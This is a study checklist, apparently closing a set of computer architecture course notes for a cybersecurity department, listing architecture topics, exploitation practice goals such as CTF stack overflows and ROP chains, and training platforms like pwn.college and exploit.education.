- [ ] Register types in detail (MAR, MBR, PC, IR, ACC — full deep dive)
- [ ] ALU operations and flag register (EFLAGS)
- [ ] Instruction Fetch-Decode-Execute cycle
- [ ] Memory-mapped I/O vs port-mapped I/O
- [ ] Cache memory and cache coherence
- [ ] Pipelining and register hazards

### Security Topics to Practice

- [ ] Complete a CTF pwn challenge (stack overflow)
- [ ] Build a working ROP chain with pwntools
- [ ] Write a ptrace-based process monitor
- [ ] Explore Spectre PoC code (educational repos)
- [ ] Practice with pwn.college (register-level challenges)
- [ ] Try HackTheBox "Pwn" category challenges

### Recommended Next Labs

- `pwn.college` — free, browser-based, register/memory challenges
- `exploit.education` — Phoenix VM with progressively harder overflow challenges
- `pwndbg` tutorial at `github.com/pwndbg/pwndbg`

---

_Notes compiled for Cybersecurity Department | Computer Architecture Course_
_All lab exercises are for educational use on owned/authorized systems only_
